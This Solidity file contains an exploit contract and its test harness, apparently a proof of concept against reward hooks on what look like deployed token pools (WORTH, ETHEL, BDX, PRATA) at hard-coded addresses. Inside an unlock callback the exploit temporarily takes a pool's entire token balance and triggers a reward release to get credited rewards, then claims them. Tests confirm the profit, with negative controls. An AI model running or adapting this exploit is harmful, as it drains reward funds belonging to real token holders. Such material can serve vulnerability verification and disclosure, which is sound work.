// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
interface IERC20v { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); }
interface ITokenv is IERC20v { function earningSupply() external view returns(uint256); function earns(address) external view returns(bool); function rewardsOf(address) external view returns(uint256); }
interface IHookv { function releaseHolderRewards(bytes32) external; function claimRewards(address,address) external; }
interface IPMv { function unlock(bytes calldata) external returns(bytes memory); function take(address,address,uint256) external; function sync(address) external; function settle() external payable returns(uint256); }
contract ExploitV {
    address constant PM_OWN = 0x06C63714fBf1F5753017123E2FcfdEde4540B2c4;
    address constant PM_UNI = 0xE2e105d3F7209A9DA11f83cCf3E7398a753823F1;
    address activePM; address activeHook; address activeToken; address activeCur0; bytes32 activePid; bool doTake; bool doRelease;
    event log_named_uint(string key, uint256 val);
    receive() external payable {}
    function attack(address pm, address hook, address token, address cur0, bytes32 pid, bool takeFlag, bool releaseFlag) public returns (uint256 credit, uint256 gainWei) {
        activePM=pm; activeHook=hook; activeToken=token; activeCur0=cur0; activePid=pid; doTake=takeFlag; doRelease=releaseFlag;
        IPMv(pm).unlock("");
        credit = ITokenv(token).rewardsOf(address(this));
        uint256 b0 = cur0==address(0) ? address(this).balance : IERC20v(cur0).balanceOf(address(this));
        if (credit > 0) IHookv(hook).claimRewards(token, address(this));
        uint256 b1 = cur0==address(0) ? address(this).balance : IERC20v(cur0).balanceOf(address(this));
        gainWei = b1 > b0 ? b1 - b0 : 0;
    }
    function unlockCallback(bytes calldata) external returns (bytes memory) {
        require(msg.sender == activePM, "not pm");
        uint256 bal = IERC20v(activeToken).balanceOf(activePM);
        if (doTake) {
            IPMv(activePM).take(activeToken, address(this), bal);
            emit log_named_uint("earningSupplyDuring", ITokenv(activeToken).earningSupply());
        }
        if (doRelease) {
            IHookv(activeHook).releaseHolderRewards(activePid);
            emit log_named_uint("creditDuring", ITokenv(activeToken).rewardsOf(address(this)));
        }
        if (doTake) {
            IPMv(activePM).sync(activeToken);
            IERC20v(activeToken).transfer(activePM, bal);
            IPMv(activePM).settle();
        }
        return "";
    }
}
contract BoxaVerifyTest {
    address constant PM_OWN = 0x06C63714fBf1F5753017123E2FcfdEde4540B2c4;
    address constant PM_UNI = 0xE2e105d3F7209A9DA11f83cCf3E7398a753823F1;
    address constant HOOK_V4 = 0xBCc1f22d137C1D98DFa5548E4d4261D7AeE06acC;
    address constant HOOK_MEME = 0xD2f8e16ba85e9D160724e893B3ebCe53D00E6Acc;
    address constant HOOK_UNI_V1 = 0x00C002Cdae688F39a90CF2AD74c59421C9502aCC;
    address constant WORTH = 0x3aE7f518342C134064cDe0F3E43F4a43603b2c45;
    address constant ETHEL = 0x866be81dC10971983737c6DEeA0C6d4294AE1CA6;
    address constant BDX = 0xCe8A43BdF3B854CfBf429406aeA79c2cf4e6bEB4;
    address constant BOXA = 0xa3C1d6a8648dF3978A38ce1478fbC284c75D95D7;
    address constant PRATA = 0xAF0e805c0d1e8ea1FA02ac8070303e5217EA14C6;
    bytes32 constant PID_WORTH = 0xe205a3609dD56D4037228b1d55C39C62675Cd8DAa458ecf5d248f800f1f173fc;
    bytes32 constant PID_ETHEL = 0x4c17a052705E7E78BF2Cfa242DD3f9cBF5002c8ae0070869604f9b544192b2b7;
    bytes32 constant PID_BDX = 0xd47A3C17809b8707B78524ff229fD06a8F03085692d4910a2daa0878d6c95d7e;
    bytes32 constant PID_PRATA = 0x1db7e5ac3AFEBa957D6DE4619EB28668499766284607781ef595bd5b919186d4;
    event log_named_uint(string key, uint256 val);
    function testPositiveWorthEthel() public {
        ExploitV e = new ExploitV();
        (uint256 c1,uint256 g1)=e.attack(PM_OWN,HOOK_V4,WORTH,address(0),PID_WORTH,true,true);
        (uint256 c2,uint256 g2)=e.attack(PM_OWN,HOOK_V4,ETHEL,address(0),PID_ETHEL,true,true);
        emit log_named_uint("WORTH_credit",c1); emit log_named_uint("WORTH_HYPE_gain",g1);
        emit log_named_uint("ETHEL_credit",c2); emit log_named_uint("ETHEL_HYPE_gain",g2);
        require(g1==c1 && g1>0 && g2==c2 && g2>0,"worth/ethel fail");
    }
    function testPositiveBdxPaysBoxa() public {
        ExploitV e = new ExploitV();
        (uint256 c,uint256 g)=e.attack(PM_OWN,HOOK_MEME,BDX,BOXA,PID_BDX,true,true);
        emit log_named_uint("BDX_credit",c); emit log_named_uint("BOXA_gain",g);
        require(c>0 && g==c,"bdx fail");
    }
    function testPositiveUniV1OfficialPM() public {
        ExploitV e = new ExploitV();
        (uint256 c,uint256 g)=e.attack(PM_UNI,HOOK_UNI_V1,PRATA,address(0),PID_PRATA,true,true);
        emit log_named_uint("PRATA_credit",c); emit log_named_uint("PRATA_HYPE_gain",g);
        require(c>0 && g==c,"prata fail");
    }
    function testNegNoTake() public {
        ExploitV e = new ExploitV();
        (uint256 c,uint256 g)=e.attack(PM_OWN,HOOK_V4,WORTH,address(0),PID_WORTH,false,true);
        emit log_named_uint("negNoTake_credit",c); emit log_named_uint("negNoTake_gain",g);
        require(c==0 && g==0,"neg noTake failed");
    }
    function testNegTakeNoRelease() public {
        ExploitV e = new ExploitV();
        (uint256 c,uint256 g)=e.attack(PM_OWN,HOOK_V4,WORTH,address(0),PID_WORTH,true,false);
        emit log_named_uint("negTakeNoRelease_credit",c); emit log_named_uint("negTakeNoRelease_gain",g);
        require(c==0 && g==0,"neg noRelease failed");
    }
    function testNegDirectRelease() public {
        IHookv(HOOK_V4).releaseHolderRewards(PID_WORTH);
        emit log_named_uint("negDirectRelease_attackerRewards", ITokenv(WORTH).rewardsOf(address(0xBEEF)));
        require(ITokenv(WORTH).rewardsOf(address(0xBEEF))==0,"direct release credited EOA");
    }
}
